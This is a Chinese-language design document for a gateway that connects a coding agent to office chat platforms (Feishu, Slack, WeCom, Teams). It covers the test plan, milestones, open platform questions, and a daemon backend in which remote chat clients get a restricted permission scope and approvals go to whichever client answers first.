| CG-D6 | 工具输出 | **默认不发**；按钮取，只给所有者，进私聊 | 默认发摘要（前若干行） |
| CG-D7 | 与 Phase 4 的关系 | 办公软件先覆盖手机上的审批与通知；**手机 App 的范围在 Phase 1 之后按使用情况再定** | 照原计划同时做手机 App |
| CG-D8 | 分发 | **npm 包**，agent 按版本与 sha256 下载 | 单文件程序；或者走 Python 路线时并进冻结的 `zycode-agent` |
| CG-D9 | 信任问题的协议 | **先把现有形状登记**（只补文档），识别函数抽成共享的一份；以后视需要加 `_meta` 类型键（新项，过准入规则） | 不登记，继续靠形状猜 |
| CG-D10 | Teams 的公网入口 | **v1：用户或组织提供隧道（Dev Tunnels 持久隧道）或反向代理**，网关只开本机入口 | 一开始就做组织自托管的 `zycode-chat-relay`，开发机完全不需要入站路径 |
| CG-D11 | 企业微信的主动消息 | **已定**（2026-11-29）：智能机器人可以主动发消息（`aibot_send_msg`），前提是用户在这个会话里先发过消息；回复窗口外的消息与发到私聊的审批都用它，不加企业自建应用 | 一开始就同时配智能机器人与自建应用 |

---

## 10. 测试计划

**第一版已有的测试**（pytest，`packages/pi-chat-gateway/tests/`，2026-11-28 在 Linux 上 60 个通过）：`test_chat_units.py`（配置、文字表、配对与授权、存储、信任、审批、命令、脱敏与链接、拆分、卡片、agent 的环境）；`test_chat_agent.py`（对着真实 agent：文字回合、允许一次、拒绝与陌生人的点击、超时、信任问题自动拒绝且扩展没有运行、`/proc/<pid>/environ` 里没有凭据、steer 后停止并提示没送达、`/btw` 不写会话文件、`agent.toml` 的 always-approve 被切回 ask、陌生人与配对、重投的事件只处理一次）；`test_chat_feishu.py`（事件与卡片点击的解析、卡片 JSON 2.0、发送、话题回复、更新、表情、图片、在连接线程里应答点击）；`test_chat_cli.py`。2026-12-08 加了命令入口的测试：`test_chat_commands.py`（命令表只有一份、`/help` 的卡片与按钮、`/sessions` 与 `/resume <序号>`、`/project new` 与 `remove` 的每条规则，对着真实的 agent 与内存平台）；`test_chat_slack.py` 的斜杠命令、manifest 与 README 对照；`test_chat_wecom.py` 的帮助卡片。2026-12-09 加了 `test_chat_always_approve.py`（对着真实的 agent：没有 `allow_always_approve` 就进不去；`/mode always-approve` 在会话有消息与没有消息时各走哪条路；`start_mode`；只有所有者发言的群与私聊一样；群里还有别人时：`start_mode` 不起作用、只有所有者能进、别人（包括在路上的消息与排队的消息）不交给 agent、换成新会话、模式开着时拒绝 `/resume`，私聊的会话不影响同一 agent 进程里的群会话；X7 的标志只在要这个模式时出现在请求里；从不发 X8；信任问题仍然答"否"；网关重启后，`start_mode` 的会话带着标志恢复；没有消息的会话换成新会话时，带走所有者选的思考级别；agent 丢了标志时的退路；审计日志）。下面是第二版写的完整计划，没做的部分在后续里程碑里。

1. **单元测试**（vitest，与 `vscode/` 相同；不联网，不启动 agent）：
   - 配置：拒绝没有 `allow_always_approve` 的 `always-approve`、相对路径、不存在的项目、未知平台、`listen` 不是本机地址、webhook 平台缺少租户或 App ID。
   - 身份：配对码一次有效、10 分钟过期、输错锁定；白名单；租户不对时丢弃；每个命令的授权表。
   - 审批：nonce、第一次点击生效、重复点击无效、非审批人被拒、超时选 `reject-once`。
   - 信任：形状完全符合时自动选 `dont-trust-project`；形状不全时也拒绝（这部分测试放在 `clients/core/`，VS Code 插件也跑）。
   - 渲染：卡片原语到 Block Kit、Adaptive Card、飞书卡片 JSON 2.0、企业微信模板卡片的转换；Markdown 方言；拆分边界；图片语法改成纯文本；链接处理；脱敏；每条出站消息都带关预览的参数。
   - 节流：增量合并、限流退避、流式的时长或大小到上限时换新流；Teams 在群聊里不用流式。
   - 入口：只接受 `POST /api/messages`；JWT 签名、颁发者、受众、租户任何一项不对都拒绝（用测试自签的密钥与伪造的元数据端点）。
2. **对着真实 agent 的集成测试**（不联网，用内存平台 `fake.ts`；CI 里装好 Python 与 `pi-agent-cli`，像 VSIX 冒烟测试那样）：
   - `python -m pi_agent_cli`，`PI_USE_MOCK=1`：文字回合的流式与最终消息。
   - `packages/pi-agent-cli/tests/_tool_agent.py`，`PI_TEST_PERMISSION=ask`，`PI_TEST_TOOL_CALL` 设成 `write` 或 `bash`：允许则运行、拒绝则不运行、超时拒绝、审批中 `/stop` 得到取消。
   - steer：回合进行中发消息，走 `pi/session/steer`；被读到时标 ✅；回合在读到前结束时，`clearedSteerIds` 里的消息标 ❌ 并提示重发。
   - `/btw`：走 X10；会话文件前后逐字节相同。
   - 信任：项目里放一个 `.pi-python/extensions/x.py`、信任存储为空，确认网关自动拒绝、会话继续、扩展没有加载。
   - 环境：在 Linux 上读 `/proc/<agent pid>/environ`，确认没有网关的凭据变量。
   - 生命周期：网关重启后 `session/resume`；杀掉 agent 进程后，等待中的审批被取消、下一条消息重启 agent。
   - 隔离：两个项目的会话在两个 agent 进程里；网关从不发 X8（在测试里拦截所有出站的扩展通知）。
   - 多平台：两个内存平台同时连着，一个断开不影响另一个；会话的审批只发到它所在的平台。
3. **适配器测试**：每个平台用录下来的事件与接口载荷做回放，不联网。
4. **手工清单**（每个平台、每次发布，用真实的租户）：配对；私聊里一个完整回合；手机上审批；流式；steer；`/btw`；链接确实没有预览；发文件；断网后自动重连；Teams 经隧道的入口；企业微信的回复窗口到时的提示。
5. **CI**：新增 `.github/workflows/chat-gateway.yml`，在 `apps/chat-gateway/**`、`clients/**` 或它自己变化时运行 `npm run check` 与集成测试；`vscode-extension.yml` 的路径加上 `clients/**`（审计 RM-14）。

---

## 11. 里程碑

按第三版的决定（首发飞书、Python、个人模式）重排：

| 里程碑 | 内容 | 状态与退出门禁 |
|--------|------|----------------|
| G1：飞书个人模式 MVP | 核心、内存平台、飞书适配器；私聊与绑定的群（话题即会话，群里的审批进所有者私聊）；`ask` 与可选的 `auto`；审批卡片；steer；`/btw`；`/stop`、`/new`、`/project`、`/resume`、`/mode`、`/model`、`/thinking`、`/status`、`/help`；图片输入；节流更新的共享卡片；配对；审计日志 | **代码与自动测试已有**（§10）。还差：在真实飞书租户上走一遍手工清单（§10 第 4 条），之后才能标为可用 |
| G2：飞书完整体验 | CardKit 流式卡片（已实现，2026-11-29）；会话的单一写者（已实现，2026-11-29，在 agent 里，X11）；`tool_output = "on_request"`（按钮取输出与 diff，发文件）；服务安装的示例；发布到 PyPI（`release.yml`） | 新增功能的测试；手工清单 |
| G3：更多办公软件 | Slack（Socket Mode，已实现，2026-11-29）、企业微信（智能机器人长连接，已实现，2026-11-29）、Teams（本机入口与隧道，§2.5）、钉钉；那时再定实现语言是否仍是 Python；README 的 Status 表与网站同步；ACP 扩展登记补上信任问题的形状（网关作为 X9、X10 的客户端，G1 已登记） | 每个平台的测试与手工清单；入口的安全测试 |
| G4：接 daemon（路线图 Phase 1 之后） | `DaemonBackend`；会话在各端之间共享；daemon 对远程客户端的权限范围沿用 §6（设计见 §13）。**代码与自动测试已有**（2026-12-10，§13.7）；还差：真实租户与 Windows | daemon 的一致性用例：远程客户端不能信任项目；不能进入 `always-approve`，除非 daemon 本机的 `[daemon] remote_always_approve` 打开（§13.8 第 1 项，用户，2026-12-10） |

---

## 12. 未决问题与要核实的平台细节

1. **团队模式**（v1 不做）：要按用户隔离进程或容器、按用户的模型凭据与额度、按用户的项目信任与审计。届时另写设计。
2. **Teams**：机器人消息里的链接会不会出预览、能不能关；单条消息与 Adaptive Card 的大小上限；一对一流式在 iOS 上的支持（微软文档的新旧两版说法不同）；单租户机器人在个人模式下的注册步骤；Universal Actions 在所有客户端上的表现。
3. **飞书 / Lark**：卡片按钮的回调走长连接（SDK 源码已确认，§3.3），但没有在真实租户上验证，响应时限也没有实测；表情回应的类型名（`OnIt`、`DONE`、`CrossMark`）与开发者后台的权限名没有核对；CardKit 流式卡片（文档说流式模式开启 10 分钟后自动关闭，网关按此重开）还没在真实租户上跑过：流式文本、重开、流式期间的摘要、手机端的打字效果；Lark 国际版的长连接与 CardKit 是否与飞书完全一致（现有资料是第三方的）；卡片里的链接会不会出预览（网关反正把链接改成代码样式）。
4. **企业微信**：智能机器人能否主动发消息（CG-D11）；"一个机器人一条长连接"与"10 分钟内结束流式"的官方出处；链接预览能不能关。`/help` 的按钮卡片点过一次以后，按钮还能不能再点（文档没写；网关点后不更新卡片）。
5. **Slack**：流式接口在私聊与频道里的可用范围；Socket Mode 应用能否上架 Marketplace（只影响公开分发）。斜杠命令在真实工作区里的表现：Slack 是否列出 manifest 的命令、信封是否是适配器期望的形状、确认里的提示是否只有发送者看得见、私聊里直接发 `/new` 是否真的到不了网关、斜杠前加一个空格是否让它成为普通消息。已经装好的应用要补 `commands` 权限、加命令并重新安装（README 写了步骤）。
6. **钉钉**：Node SDK 只有 beta 版本时的取舍（CG-D2）。
7. **断线期间的消息**：各平台会不会重投、重投多久，不同。网关重连后不补拉，文档写明。
8. **单一写者**：路线图 D8 定下来之前，同一会话两边同时继续的风险，只能靠 §4 第 6 条的提醒。
9. **语音消息**：平台能转文字的是否收，v1 不做。
10. **包名**：npm 包名（`zycode-chat` 是否可用）与路线图 D1 一起定。

## 13. G4：`DaemonBackend`（网关作为 daemon 的远程客户端）

> 2026-12-10 第一稿。第 13.8 条的三个点由用户在同一天决定。

### 13.1 目的与范围

1. 网关可以不自己启动 agent，而是连到本机的 `zycode-daemon`，作为它的一个**远程客户端**。会话在 daemon 里。桌面端、`zypi attach` 与聊天看到同一个会话：在桌面端开始的会话，可以在聊天里看进度、审批；反过来也可以。
2. `AgentPool` 后端保留，不变。两种后端由 `chat.toml` 的 `[gateway] backend` 选（第 13.8 条第 2 项）。
3. 不在本节：经 E2EE 中继连远端的 daemon（路线图 Phase 4）；网关与 daemon 不在同一台机器上的部署。

### 13.2 接口：与 `AgentPool` 对齐

`SessionRunner` 只用到后端的一小组操作。`DaemonBackend` 提供同名、同签名的操作，所以运行器的代码基本不变：

| 运行器用到的（`AgentPool` / `AgentProcess`） | `DaemonBackend` 的做法 |
|---|---|
| `pool.get(project)` → 一个项目的句柄 | 返回 `DaemonProject`（一个项目一个；所有项目共用一条 daemon 连接） |
| `running`、`reap_idle`、`drop`、`close_all` | `running`：句柄可用时为真。`reap_idle`：什么都不做（agent 由 daemon 管；会话保持附着，聊天才能看到别的客户端在里面做的事）。`drop`：`detach` 该项目的会话。`close_all`：关连接（daemon 照常运行） |
| `new_session(always_approve)` | `zycode/session/create { cwd, permission_mode, engine? }`，再 `attach` |
| `resume_session(id, always_approve)` | `zycode/session/load { session_id, cwd, permission_mode }`，再 `attach`。会话已在 daemon 里打开时（`already_open`），用 `set_permission_mode` 设模式 |
| `list_sessions()` | `zycode/session/history { cwd, limit }`（含桌面端开的会话） |
| `set_mode(id, mode)` | `zycode/session/set_permission_mode` |
| `set_config_option(id, model / thought_level)` | `zycode/session/set_model`、`set_thinking_level`；配置项由 `SessionMeta.models` 与 `thinking_levels` 合成为 ACP 的形状 |
| `prompt(id, blocks)` | `zycode/session/prompt { text, attachments }`；图片块变成 `attachments` |
| `cancel`、`steer`、`btw`、`btw_cancel` | `zycode/session/cancel`、`steer`、`btw`、`btw_cancel` |
| `info.steer`、`info.btw` | 总为真（daemon 一定提供） |
| ACP 的回调（`session_update`、`request_permission`、`pi/queue_update`、`pi/btw_update`） | daemon 的事件经一个翻译层，变成同样的回调，交给同一个 `SessionRouter`（第 13.4 条） |

agent 的环境照旧从 `agent_env.py` 来：网关拉起 daemon 时用去掉凭据的环境（§7.2 第 4 条），daemon 的 worker 继承它。网关连到一个**已经在运行**的 daemon 时，daemon 的环境不由网关决定。

### 13.3 发现、拉起与鉴权

1. **发现**：读 `<home>/daemon/daemon.json` 与 `daemon.token`（路线图 §3.2.2）。`<home>` 与网关的相同（`pi_home()`）。
2. **连接**：Local IPC（POSIX 是 Unix domain socket，Windows 是 named pipe），一行一个 JSON-RPC 帧；只用 Python 标准库（`asyncio`）。不用 WebSocket 端口。
3. **鉴权**：第一个请求是 `zycode/daemon/handshake { token, client_name: "zycode-chat", client_version, protocol_version, client_scope: "remote" }`。`compatible` 为假时，网关不使用这个 daemon，说明原因后退出。
4. **拉起**：没有发现文件，或握手失败（进程已退出），网关以脱离父进程组的方式启动 `zycode-daemon --home <home>`（程序：`daemon_command`；否则 `ZYCODE_DAEMON_BIN`；否则网关旁边或 `PATH` 上的 `zycode-daemon`），然后最多等 15 秒，直到发现文件出现且握手成功。两个客户端同时拉起时，单实例锁（`daemon.lock`）只让一个留下；另一个读到发现文件后连它。
5. **断线与重连**：连接断开时，网关每次等待更长（0.5 秒起，最长 30 秒）后重连，重新握手，再对每个已附着的会话 `attach { session_id, last_epoch, after_seq }`。daemon 的 idle 退出规则（路线图 §3.2.2 第 4 条）把已连接的客户端算作活动，所以网关连着时 daemon 不会因空闲退出。

### 13.4 事件流与回合视图

1. **附着**：运行器打开一个会话时，后端 `attach` 它。第一次附着得到 `gap: true` 与 `SessionStateSnapshot`。后端记下 `daemon_epoch` 与收到的最大 `seq`。
2. **翻译**：`zycode/daemon/event` 的每个事件变成运行器已经处理的 ACP 更新：

| daemon 事件 | 交给运行器的 |
|---|---|
| `text_delta`、`thinking_delta` | `agent_message_chunk`、`agent_thought_chunk` |
| `tool_start`、`tool_update`、`tool_end`（带 `diffs`、`exit_code`） | `tool_call`、`tool_call_update`（`_meta["pi/toolName"]`、`rawInput`、`diff` 内容） |
| `session_meta_updated` | 模式变了：`current_mode_update`；模型、思考级别：`config_option_update`；命令：`available_commands_update` |
| `context_usage_updated` | `usage_update` |
| `steer_announced`、`steer_cleared` | `user_message_chunk`（`pi/steered`、`pi/steerId`）、`pi/queue_update { clearedSteerIds }` |
| `btw_delta`、`btw_done` | `pi/btw_update` |
| `approval_requested`、`approval_resolved` | 第 13.5 条 |
| `session_status_changed(busy)`、`turn_finished` | 回合的开始与结束（下面第 3 条） |
| `message_committed` | 不画（回合视图已经从增量得到同样的内容） |

3. **会话列表**（2026-12-12）：网关在 daemon 里开的会话，桌面端原来要点 Refresh 才看得到（用户在 Windows 上实测，企业微信，daemon 后端）。现在 daemon 在会话打开或离开时，向每个 `zycode/*` 客户端发 `zycode/daemon/sessions_changed`（路线图 §3.2.1），桌面端收到后刷新两个列表。网关自己忽略这个通知。`agents` 后端开的会话 daemon 不知道，桌面端照旧要点 HISTORY 的 Refresh（定时刷新没有做：没有确认 nsh 运行时有计时器）。
4. **别的客户端开始的回合**：会话变成 `busy`，而网关自己没有发 `prompt` 时，运行器开一张回合卡片，开头写"这一轮从另一个客户端开始"，之后照常更新；`turn_finished` 时关掉它。用户的提问文字不发到聊天里（它可能来自桌面端的私密上下文；只写一行来源）。
5. **网关开始的回合**：回合的结束是它的 `turn_finished` 事件。`prompt` 请求的应答可能先于这一轮最后的事件到达（daemon 从另一个任务发事件），所以应答到了以后，后端最多再等 5 秒的 `turn_finished`（实现时发现：只看应答，回合卡片会丢掉回答）。连接在回合中断开时，回合在 daemon 里继续（路线图 RM-2）；网关重连后等 `turn_finished` 事件，或快照里的 `status: idle`，再结束这张卡片。
6. **缺口快照**（`gap: true`，重连后或 daemon 重启后）：
   - `daemon_epoch` 没变：用快照替换后端的投影。快照里 `in_flight_assistant` 的文字替换回合卡片里的回答；`pending_approvals` 中网关没有卡片的，补发审批卡片；网关有卡片、快照里已经没有的，按"已在别处处理"关掉。
   - `daemon_epoch` 变了（daemon 重启）：会话已不在 daemon 的内存里。正在跑的回合标为"已中断"，等待中的审批按"取消"关掉；下一条消息时再 `session/load`。

### 13.5 多客户端审批：第一个有效回答生效

1. daemon 的 `ApprovalBroker` 是唯一的仲裁者（路线图 §3.2.1：任一端响应即原子消费，并广播 `approval_resolved`）。
2. `approval_requested` → 后端调用运行器的 `on_permission`，运行器照旧发审批卡片（含 §6.1 的全部规则）。卡片的按钮值仍带网关自己的审批 id 与 nonce；后端另记 daemon 的 `request_id`。
3. 聊天里点了按钮：网关先按 §6.1 第 3 条检查，再发 `zycode/approval/respond { request_id, decision: <选项 id> }`。`claimed: false`（桌面端先答了）时，卡片改成"已在另一个客户端处理"。
4. 桌面端先答：daemon 广播 `approval_resolved { request_id, decision }`。网关把对应的卡片改成"已在另一个客户端允许 / 拒绝 · 时间"，按钮去掉，审计日志记一行 `approval`（`actor` 为 `another-client`）。
5. 超时（`approval_timeout_minutes`）只关网关的卡片，并发 `reject` 给 daemon；daemon 已被别处答过时，`claimed: false`，不影响结果。

### 13.6 远程客户端的权限范围由 daemon 执行（审计 D9）

1. **范围的来源**：握手的 `client_scope`（`"local"` 默认，`"remote"`）。连接一旦以 `remote` 握手，就不能再变成 `local`（再发一次握手时 `client_scope` 必须相同，否则拒绝）。网关只用 `remote`。
2. **daemon 对 `remote` 连接执行的规则**（不依赖网关自己遵守）：
   1. **方法白名单**：只允许握手、`daemon/status`、`attach`、`detach`、`session/create`、`list`、`history`、`history_page`、`load`、`prompt`、`cancel`、`steer`、`btw`、`btw_cancel`、`set_permission_mode`、`set_model`、`set_thinking_level`、`approval/respond`；以及表单问题的 `daemon/capabilities`、`question/list`、`question/respond`（用户，2026-12-24，Phase 4 计划 Q8；网关不使用它们）。别的方法（`workspace/*`，含 `trust_set`；`config/*`；`handoff/open`；`drain_and_restart`；`session/delete`、`close`、`compact`）一律拒绝，错误码 `-32060`（`REMOTE_CLIENT_FORBIDDEN`），`data.reason = "remote_client_forbidden"`。白名单是失败时关闭：新加的方法默认对远程客户端关闭。
   2. **项目信任**：`approval/respond` 回答一个项目信任问题（`kind: project_trust`）时一律被拒绝（同一错误），"信任"与"不信任"都不行（第 13.8 条第 3 项）。网关也不答：它在聊天里写一行"这个项目在等本机信任"，等桌面端或 `zypi` 回答；`/stop` 照旧可以停止这一轮。
   3. **`allow_always`**：`approval/respond` 选中 `kind` 为 `allow_always` 的选项（或 `decision = "allow_always"`），被拒绝。这与 §6.1 一致：聊天从不给"总是允许"。
   4. **`always-approve`**（第 13.8 条第 1 项）：默认拒绝。`session/create` 与 `session/load` 的 `permission_mode = "always-approve"`、`set_permission_mode("always-approve")` 都被拒绝（同一错误）。只有 daemon 自己的配置 `<home>/agent.toml` 的 `[daemon] remote_always_approve = true` 打开时才放行；daemon 每次请求时读这个文件，所以改了不用重启。远程连接不能改它（`config/*` 不在白名单里），项目里的文件也不能（它在 home 里）。放行时 daemon 的其他规则照旧：文件夹要在 daemon 里被信任（`check_permission_mode_allowed`）。请求不带 `permission_mode`，而 `agent.toml` 的默认值是 `always-approve` 时，同一个开关也有效：开关关着，会话改为 `ask`，聊天里说明原因（已定，`limit_default_mode`；用户，2026-12-25）。网关这一侧照旧要 `allow_always_approve = true`，并照旧执行 §6.2 第 3 条的群规则。
3. **限度**（要写进用户文档）：daemon 信任的是"这条连接自己声明的范围"。拿到 `daemon.token` 的本机进程（同一用户）可以声明 `local`，所以这不是对同一用户的恶意进程的边界；它防住的是网关的缺陷与经聊天进来的请求（这些都走网关以 `remote` 打开的连接）。与 AHP 设计 D17 的说法相同：令牌就是完全控制权。

### 13.7 测试（2026-12-10，只在 Linux 上运行过）

1. Rust：`crates/zycode-daemon/tests/g4_remote_client.rs`（4 项，经真实的 IPC）：远程客户端不能 `workspace/trust_set`，也不能回答信任问题（"信任"与"不信任"都不行），本机客户端可以；不能进入 `always-approve`（`create`、`load`、`set_permission_mode`），`[daemon] remote_always_approve = true` 之后可以，且不用重启；不能选 `allow_always` 的选项，可以"允许一次"，第二个回答得到 `claimed: false`；白名单外的方法被拒绝；再握手不能变回 `local`，未知的范围被拒绝，本机连接可以收窄为 `remote`。变异检查：去掉远程检查后 4 项都失败。已有的 crates 测试照旧通过（`cargo test --workspace`：667 项）。
2. Python：`packages/pi-chat-gateway/tests/test_chat_daemon.py`。单元测试 5 项：配置、事件翻译、设置与审批的形状、审批在别处被答（关闭，或聊天的回答输掉后重画）。集成测试 7 项，内存平台 + 真实的 `zycode-daemon` 二进制（`--mock-engine`，即 LLM 的替身，不联网），第二条本机连接扮演桌面端：网关拉起 daemon、一个回合、daemon 的环境里没有网关的凭据；审批由聊天回答；审批由本机客户端先回答，聊天的卡片改成"已在另一个客户端拒绝"，之后的点击无效，审计日志有记录；本机客户端开始的回合在聊天里显示，聊天能审批它，本机客户端的文字不发到聊天；信任问题等本机客户端，网关的连接回答被拒绝；连接断开后重连，审批不重复，点击照常生效；`always-approve` 没有 daemon 的开关时被拒绝，有开关时进入。
3. 为了这些测试，daemon 的 mock 引擎的 `/approve` 改为也接受选项 id（`allow-once`、`reject-once`），与真实的 worker（`resolve_permission_outcome`）一致。
4. 没有测：Windows（`daemon_client.py` 的 named pipe 没有运行过）与 macOS；网关后面是真实的 Python 或 Rust agent；回合中 daemon 重启；daemon 的缓冲区丢了事件后的缺口快照；图片附件。

### 13.8 要用户决定的点

1. **`always-approve` 的冲突。** §0.1 第 6 条与 §6.2 第 3 条（用户，2026-12-09）允许所有者在 `chat.toml` 打开 `allow_always_approve` 后从聊天进入 `always-approve`；§11 的 G4 门禁原来写的是"远程客户端不能进入 `always-approve`"。已定，daemon 默认拒绝远程客户端的 `always-approve`，只有 daemon 本机的开关（`agent.toml` 的 `[daemon] remote_always_approve = true`，网关不能改）打开时才放行；网关这一侧仍要 `allow_always_approve` 与 §6.2 的群规则；G4 门禁的文字照此改（用户，2026-12-10）。开关的名字与位置是实现者的选择。
2. **默认后端与配置项。** 已定，`[gateway] backend = "agents" | "daemon"`，默认 `"agents"`（现在的 `AgentPool`）；选 `"daemon"` 时，没有运行的 daemon 由网关拉起（用户，2026-12-10）。
3. **daemon 模式下的项目信任问题。** 现在（§6.3）`AgentPool` 后端里网关自己立刻答"不信任"。已定，daemon 后端里网关不答，等本机客户端（桌面端、`zypi`）回答；daemon 拒绝远程连接对信任问题的任何回答，包括"不信任"（用户，2026-12-10）。`AgentPool` 后端照旧答"不信任"。

---

## 参考

- Slack：[chat streaming 的更新说明（2025-10-07）](https://docs.slack.dev/changelog/2025/10/7/chat-streaming)；[`chat.startStream`](https://docs.slack.dev/reference/methods/chat.startStream/)；[`chat.stopStream`](https://docs.slack.dev/reference/methods/chat.stopStream)；[`slack_sdk` 的 `chat_stream`](https://docs.slack.dev/tools/python-slack-sdk/reference/web/chat_stream.html)。
- Microsoft Teams：[Stream bot messages](https://learn.microsoft.com/en-us/microsoftteams/platform/bots/streaming-ux)；[Teams SDK](https://learn.microsoft.com/en-us/microsoftteams/platform/teams-sdk/)；[Teams SDK：本机隧道](https://microsoft.github.io/teams-sdk/developer-tools/local-tunnels)；[Teams AI Library 更名与更新（2025-11-18）](https://devblogs.microsoft.com/microsoft365dev/announcing-the-updated-teams-ai-library-and-mcp-support/)；[Bot Framework 的支持状态](https://learn.microsoft.com/en-us/bot-framework/resources-support)；[从 Bot Framework 迁移到 Agents SDK](https://learn.microsoft.com/en-us/microsoft-365/agents-sdk/bf-migration-guidance)；[多租户机器人弃用的问答](https://learn.microsoft.com/en-gb/answers/questions/2282177/what-impact-will-the-deprecation-of-multi-tenant-c)。
- 飞书 / Lark：[步骤三：接收事件（含长连接的鉴权说明）](https://open.feishu.cn/document/ukTMukTMukTM/uYDNxYjL2QTM24iN0EjN/event-subscription-configure-/encrypt-key-encryption-configuration-case.md)；[卡片交互机器人的示例代码说明](https://open.feishu.cn/document/uAjLw4CM/uMzNwEjLzcDMx4yM3ATM/develop-a-card-interactive-bot/explanation-of-example-code.md)；[CardKit：配置卡片变量](https://open.feishu.cn/document/feishu-cards/feishu-card-cardkit/configure-card-variables.md)；[更新已发送的消息卡片](https://open.larkoffice.com/document/server-docs/im-v1/message-card/patch.md)；[`lark-oapi`（PyPI）](https://pypi.org/project/lark-oapi/1.6.0/)；第三方的 Lark 接入说明：[chat-sdk.dev：Lark / Feishu](https://chat-sdk.dev/adapters/vendor-official/lark)。
- 企业微信：[`@wecom/aibot-node-sdk` 的 README](https://cdn.jsdelivr.net/npm/@wecom/aibot-node-sdk@1.0.7/README.md)；[被动回复消息](https://developer.work.weixin.qq.com/document/path/101031)；[阿里云 DataWorks：接入企业微信（长连接与回调两种模式）](https://help.aliyun.com/zh/dataworks/user-guide/dataclaw-integrates-enterprise-wechat)。
- 钉钉：[`dingtalk-stream`（PyPI）](https://pypi.org/project/dingtalk-stream)；[阿里云：AgentRun 接入钉钉（AI 卡片流式更新的权限）](https://help.aliyun.com/zh/functioncompute/connect-agentrun-to-dingtalk)。
- Google Chat：[Build a Google Chat app behind a firewall with Pub/Sub](https://developers.google.com/chat/how-tos/pub-sub)。
- 链接预览与图片外传的攻击：[Embrace The Red：The dangers of AI agents unfurling hyperlinks](https://embracethered.com/blog/posts/2024/the-dangers-of-unfurling-and-what-you-can-do-about-it)；[Simon Willison：Data exfiltration from Slack AI](https://simonwillison.net/2024/Aug/20/data-exfiltration-from-slack-ai/)。
